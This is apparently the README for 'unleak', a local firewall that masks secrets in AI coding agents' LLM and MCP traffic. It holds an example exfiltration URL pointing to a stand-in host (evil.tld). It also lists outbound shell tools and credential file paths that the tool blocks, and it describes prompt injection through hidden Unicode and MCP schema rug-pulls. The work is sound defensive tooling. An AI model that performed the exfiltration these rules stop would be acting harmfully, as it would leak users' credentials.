# unleak

Local secret, PII, and MCP firewall for AI coding agents. Keeps `.env` values, API keys, private keys, database DSNs, and optional PII off LLM provider servers while your agent keeps working normally. Single zero-dependency Go binary.

[![GitHub Stars](https://img.shields.io/github/stars/Uhudsavasindankacanokcu2/unleak?style=flat&logo=github)](https://github.com/Uhudsavasindankacanokcu2/unleak/stargazers)
[![Downloads](https://img.shields.io/github/downloads/Uhudsavasindankacanokcu2/unleak/total?style=flat)](https://github.com/Uhudsavasindankacanokcu2/unleak/releases)
[![Release](https://img.shields.io/github/v/release/Uhudsavasindankacanokcu2/unleak?style=flat)](https://github.com/Uhudsavasindankacanokcu2/unleak/releases)
[![CI](https://github.com/Uhudsavasindankacanokcu2/unleak/actions/workflows/ci.yml/badge.svg)](https://github.com/Uhudsavasindankacanokcu2/unleak/actions/workflows/ci.yml)
[![Go](https://img.shields.io/badge/go-1.22%2B-00ADD8?logo=go&logoColor=white)](go.mod)
[![License](https://img.shields.io/badge/license-MIT-blue.svg)](LICENSE)

<p align="center">
  <img src="assets/demo.svg" alt="unleak masking outbound secrets and restoring streamed SSE responses" width="840">
</p>

## Architecture

Coding agents pull `.env` files, stack traces, `curl` snippets, and database configs into every prompt. Plain redaction breaks tool calls and invalidates prompt caches when placeholders shift between turns.

`unleak` enforces four deterministic layers on localhost with zero LLM calls and zero external dependencies:

```
  claude / codex / gemini / opencode
        │                        │
        │ HTTP / SSE             │ stdio JSON-RPC 2.0
        ▼                        ▼
  ┌────────────┐          ┌──────────────┐
  │ unleak run │          │  unleak mcp  │
  │ / proxy    │          │  firewall    │
  └─────┬──────┘          └──────┬───────┘
        │  Aho-Corasick + rules  │  schema pin + unicode strip
        │  HMAC-SHA256 vault     │  arg restore + exfil guard
        │  exfil sink guard      │
        ▼                        ▼
  Anthropic / OpenAI /      stdio MCP server
  Gemini / Router           (filesystem, db, api...)
```

1. **HTTP/SSE Proxy (`unleak run` / `unleak proxy`):** swaps secrets with deterministic session-scoped HMAC-SHA256 placeholders that preserve format (valid JWT shape, PEM `BEGIN`/`END` headers, `sk_live_`, `AKIA`, `ghp_`, DSN host/port/db). Restores placeholders in real time across arbitrary chunk splits for Anthropic (`text_delta`, `thinking_delta`, `input_json_delta`), OpenAI Chat Completions (`content`, `reasoning_content`, `tool_calls`), OpenAI Responses API, and Gemini SSE. Hot-reloads `.env*` and `.unleak.toml` atomically without dropping connections or losing the session vault.
2. **Exfiltration Sink Guard:** enabled by default on both HTTP/SSE and MCP restoration. Tracks a rolling 256-byte window across split stream chunks and blocks restoring secrets into markdown image/link URLs (`![x](https://evil.tld/?k=...)`), raw external HTTP/HTTPS URLs, or outbound shell egress commands (`curl`, `wget`, `nc`, `scp`, `rsync`, `fetch(`, `requests.post`). Safe assignments, DSNs, and `localhost`/`127.0.0.1` restore normally; blocked sinks emit `[UNLEAK_EXFIL_BLOCKED]`.
3. **MCP stdio Firewall (`unleak mcp`):** wraps any stdio MCP server. Masks secrets returned in `tools/call`, `resources/read`, and `prompts/get`; restores vault placeholders inside `tools/call` arguments (with exfil blocking); strips hidden bidirectional/zero-width/tag Unicode runes (`U+200B..U+200F`, `U+202A..U+202E`, `U+2060..U+206F`, `U+FEFF`, `U+E0000..U+E007F`); flags injection markers; and pins tool schemas by canonical SHA-256 to block mid-session rug-pull changes.
4. **Claude Code Hooks (`unleak hook claude-code`):** deterministic `PreToolUse` / `PostToolUse` handler. Blocks bash commands that combine sensitive credential paths (`.env`, `.ssh/id_*`, `.aws/credentials`, `.kube/config`, `.netrc`, `.npmrc`, `.pypirc`, `/etc/shadow`) or `env`/`printenv` dumps with outbound network tools (exit code `2`), optionally blocks `Read` access to credential files (`--protect-files`), and masks secrets in `PostToolUse` tool output.

## How it compares

| Capability | `unleak` | `gitleaks` | `trufflehog` | `env-cloak` |
| --- | :---: | :---: | :---: | :---: |
| Single zero-dependency Go binary | yes | yes | yes | no |
| Live LLM HTTP/SSE proxy (cache-stable HMAC tokens) | yes | no | no | partial |
| Streamable HTTP/SSE + stdio MCP firewall | yes | no | no | no |
| Cross-chunk exfiltration sink guard | yes | no | no | no |
| Live localhost console (`/_unleak/ui`) | yes | no | no | no |
| Git pre-commit + `.pre-commit-hooks.yaml` + GitHub Action | yes | yes | yes | no |
| Claude Code & Cursor hooks | yes | no | no | no |

## Install

**Homebrew:**

```sh
brew install Uhudsavasindankacanokcu2/tap/unleak
```

**Install script (macOS / Linux, verifies `SHA256SUMS`):**

```sh
curl -fsSL https://raw.githubusercontent.com/Uhudsavasindankacanokcu2/unleak/main/scripts/install.sh | sh
```

**Go:**

```sh
go install github.com/Uhudsavasindankacanokcu2/unleak/cmd/unleak@latest
```

**Docker (scratch, non-root `65532:65532`):**

```sh
docker build -t unleak .
docker run --rm -p 127.0.0.1:4949:4949 unleak
```

**Prebuilt archives:** [Releases](https://github.com/Uhudsavasindankacanokcu2/unleak/releases) (`darwin`, `linux`, `windows` for `amd64` and `arm64`, plus `SHA256SUMS`).

Systemd and launchd unit templates live under [deploy/](deploy/).

## GitHub Action & pre-commit

```yaml
# .github/workflows/secrets.yml
- uses: Uhudsavasindankacanokcu2/unleak@v1.2.0
  with:
    path: .
    sarif-out: unleak.sarif
    fail-on-findings: "true"
```

```yaml
# .pre-commit-config.yaml
repos:
  - repo: https://github.com/Uhudsavasindankacanokcu2/unleak
    rev: v1.2.0
    hooks:
      - id: unleak-scan
```

Or install directly without `pre-commit`:

```sh
unleak install-hooks --agent git
unleak install-hooks --agent cursor
unleak install-hooks --agent claude-code --protect-files
```

## Quick start

Wrap any agent session (ephemeral loopback port, `.env` hot reload, key zeroed on exit):

```sh
unleak run -- claude
unleak run -- codex
unleak run -- gemini
unleak run --pii -- opencode
```

Verify all 4 deterministic engines offline:

```sh
unleak test
```

```text
ok  http/sse proxy: 7 secret classes, 3-byte splits, 0 leaks, 14 masked / 14 restored
ok  exfil sink guard: blocked split markdown image URL
ok  mcp firewall: stripped hidden unicode + blocked mid-session rug-pull
ok  claude-code hook: blocked curl .env exfiltration (exit 2)
ok  elapsed: 5.906ms
```

## Commands

| Command | Purpose |
| --- | --- |
| `unleak run [flags] -- <cmd> [args...]` | Start ephemeral proxy with hot reload and wrap coding agent |
| `unleak proxy [flags]` | Run standalone daemon (`--listen 127.0.0.1:4949`, live console at `/_unleak/ui`, `--audit file.jsonl`) |
| `unleak mcp [flags] -- <server> [args...]` | Wrap stdio MCP server with masking, unicode strip, exfil guard, `--lockfile` pinning, and `--allow-tool`/`--deny-tool` policy |
| `unleak mcp --upstream <url> [--listen 127.0.0.1:4950]` | Proxy Streamable HTTP/SSE MCP servers with the exact same JSON-RPC firewall |
| `unleak hook claude-code [--protect-files]` | Deterministic `PreToolUse` / `PostToolUse` hook handler for Claude Code |
| `unleak install-hooks --agent <claude-code\|cursor\|git> [--dry-run]` | Install Claude Code, Cursor, or git pre-commit hooks safely |
| `unleak filter [flags]` | Stream-redact secrets from stdin to stdout in shell pipelines |
| `unleak scan [--staged] [--sarif\|--json] [--exit-code] [path\|-]` | Audit directories, staged git diff, files, or stdin without printing raw secret values |
| `unleak audit-log <file.jsonl>` | Summarize metadata-only JSONL audit logs |
| `unleak stats [--listen addr] [--watch] [--json]` | Live metrics dashboard querying `/_unleak/stats` |
| `unleak doctor` | Check installed agents, `.env*` counts, `git ls-files` safety, and upstream chains |
| `unleak env [--shell sh\|fish]` | Print shell exports for standalone `proxy` mode |
| `unleak completion <bash\|zsh\|fish>` | Print shell completion script |
| `unleak test` | Run offline end-to-end verification suite |

## Supported providers and agents

| Agent / SDK | Env var injected by `unleak run` | Route |
| --- | --- | --- |
| Claude Code, Anthropic SDKs | `ANTHROPIC_BASE_URL` | `/anthropic` |
| Codex CLI, OpenAI SDKs, OpenCode | `OPENAI_BASE_URL`, `OPENAI_API_BASE` | `/openai/v1` |
| Gemini CLI, Google GenAI SDKs | `GOOGLE_GEMINI_BASE_URL`, `GEMINI_API_BASE_URL` | `/gemini` |
| OpenRouter clients | `OPENROUTER_BASE_URL` | `/openrouter/v1` |
| DeepSeek clients | `DEEPSEEK_BASE_URL` | `/deepseek/v1` |

Pre-existing `*_BASE_URL` variables are inherited automatically so `unleak` chains cleanly in front of LiteLLM, `caveman`, `magpie`, or a corporate gateway. Upstream auth headers (`Authorization`, `x-api-key`, `x-goog-api-key`) pass through untouched and are never logged.

## Detection coverage

- **`.env` literals (Aho-Corasick):** auto-discovers `.env`, `.env.local`, `.env.development`, `.env.production`, `.env.staging`, `.env.test` (plus `--env-file`). Skips safe keys (`NODE_ENV`, `PORT`, `NEXT_PUBLIC_*`, `localhost`). Registers base64, base64url, and URL-encoded variants for values >= 12 chars.
- **Provider & infra keys:** AWS access/secret keys, GCP API keys, GitHub PATs (`ghp_`, `gho_`, `ghu_`, `ghs_`, `ghr_`, `github_pat_`), GitLab PATs, Stripe keys and webhook secrets, OpenAI, Anthropic, HuggingFace, Groq, xAI, Replicate, Slack tokens and webhooks, Discord webhooks, Twilio, SendGrid, Mailgun, Resend, npm, PyPI, Docker Hub, DigitalOcean, HashiCorp Vault, Linear, Supabase, Telegram bot, Shopify, Square, Grafana, Sentry DSN.
- **Structured secrets:** PEM private key blocks, header-validated JWTs, database/broker DSNs (`postgres://`, `mysql://`, `mongodb+srv://`, `redis://`, `amqps://`, `nats://`, `kafka://`, including passwords containing `@`), inline `Authorization: Bearer/Basic` headers.
- **Context-aware entropy:** catches unlabeled high-entropy values assigned to `password`, `secret`, `api_key`, `access_token`, `client_secret`, `signing_key`, etc., filtering UUIDs, short git SHAs, SRI hashes, `${VARS}`, and common placeholders.
- **Opt-in PII (`--pii`):** email addresses, Luhn-validated credit cards, context-labeled SSNs, RFC1918 private IPv4 addresses. Add `--mask-hosts` to also mask hostnames inside DSNs.

## Configuration

Optional `.unleak.toml` in the project directory or `~/.config/unleak/config.toml`:

```toml
listen = "127.0.0.1:4949"
auto_dotenv = true
mask_encoded = true
mask_pii = false
mask_hosts = false
mask_entropy = true
entropy_threshold = 3.8
exfil_guard = true
watch_env = true
pin_mcp_tools = true
protect_files = false
fail_closed = false
env_files = [".env.local", ".env.production"]
allowlist = ['^sk_test_allowed_.*']

[upstreams]
anthropic = "https://api.anthropic.com"
openai = "https://api.openai.com"
# custom = "http://localhost:11434"

[[rules]]
name = "acme_token"
pattern = 'acme_[a-z0-9]{24}'
category = "acme"
placeholder = "acme_unlk"
```

## Benchmarks

Measured with `make bench` on Apple M2 (`darwin/arm64`, Go 1.27.4, static binary `7.2 MB`):

| Benchmark | Time/op | Bytes/op | Allocs/op |
| --- | ---: | ---: | ---: |
| `BenchmarkTokenizeHit` | 26.02 ns | 0 B | 0 |
| `BenchmarkTokenizeMiss` | 24.90 ns | 0 B | 0 |
| `BenchmarkRestoreSSE` | 7.12 us | 37,707 B | 83 |
| `BenchmarkAC500Patterns` (500 `.env` values / 5 KB) | 44.12 us | 5,304 B | 11 |
| `BenchmarkMaskRequest` (~5 KB payload) | 0.98 ms | 38,845 B | 14 |

When no secrets have been seen in a session (`vault.Len() == 0`), SSE responses bypass JSON parsing and stream line-by-line with immediate flush.

## Threat model and non-goals

What `unleak` protects against:
- Accidental leakage of `.env` values, credentials, private keys, DSNs, and optional PII in outbound LLM API payloads and MCP tool outputs.
- Restoring secrets into markdown image/link exfiltration sinks, raw external URLs, or outbound shell egress commands.
- Silent mid-session MCP tool-schema rug pulls and hidden Unicode prompt-injection characters in tool descriptions.
- Common shell exfiltration patterns via `unleak hook claude-code`.
- Secret leakage into local proxy logs (`/_unleak/stats` and `--audit` store metadata only).

What `unleak` does **not** protect against:
- Processes running outside `unleak run`, `unleak mcp`, or installed hooks. Combine `unleak` with OS sandboxing when executing untrusted prompts or repositories.
- Arbitrary encodings or ciphers invented by a model on a placeholder (for example, reversing or base64-encoding a placeholder inside its own output).
- Non-text binary uploads (text and JSON payloads are inspected; binary payloads pass through).

For security issues, see [SECURITY.md](SECURITY.md).

## Common use cases

- **Prevent AI coding agents from leaking `.env` secrets:** run Claude Code, Cursor, Codex, Gemini CLI, or OpenCode behind `unleak run` so API keys, JWTs, private keys, and database DSNs are swapped for cache-stable HMAC placeholders before leaving your machine.
- **Protect stdio and Streamable HTTP/SSE MCP servers:** wrap MCP servers with `unleak mcp` to block mid-session tool-schema rug pulls (`--lockfile`), strip hidden Unicode prompt-injection runes, enforce allow/deny tool policies, and stop exfiltration sinks.
- **Gate git commits and pull requests:** catch staged secrets with `unleak install-hooks --agent git` or `.pre-commit-hooks.yaml`, and scan repositories in GitHub Actions with SARIF 2.1.0 output.

## Related zero-dependency security tools

Install any tool via `brew tap Uhudsavasindankacanokcu2/tap`:

| Tool | Purpose | Stack |
| --- | --- | --- |
| [unleak](https://github.com/Uhudsavasindankacanokcu2/unleak) | Local secret, PII, and stdio/HTTP MCP firewall for AI coding agents | Go (stdlib) |
| [unphone](https://github.com/Uhudsavasindankacanokcu2/unphone) | CLI egress monitor, telemetry snitch, and encrypted DoH/DoT DNS sinkhole | Go (stdlib) |
| [reproof](https://github.com/Uhudsavasindankacanokcu2/reproof) | Binary supply-chain diff & hardening verifier for ELF, Mach-O/Fat, PE | Rust (stdlib) |
| [airghost](https://github.com/Uhudsavasindankacanokcu2/airghost) | Zero-root LAN, Tuya IoT, UPnP IGD, and hidden camera scanner | Go (stdlib) |

## Star History

<a href="https://star-history.com/#Uhudsavasindankacanokcu2/unleak&Date">
 <picture>
   <source media="(prefers-color-scheme: dark)" srcset="https://api.star-history.com/svg?repos=Uhudsavasindankacanokcu2/unleak&type=Date&theme=dark" />
   <source media="(prefers-color-scheme: light)" srcset="https://api.star-history.com/svg?repos=Uhudsavasindankacanokcu2/unleak&type=Date" />
   <img alt="Star History Chart" src="https://api.star-history.com/svg?repos=Uhudsavasindankacanokcu2/unleak&type=Date" />
 </picture>
</a>

## License

[MIT](LICENSE)
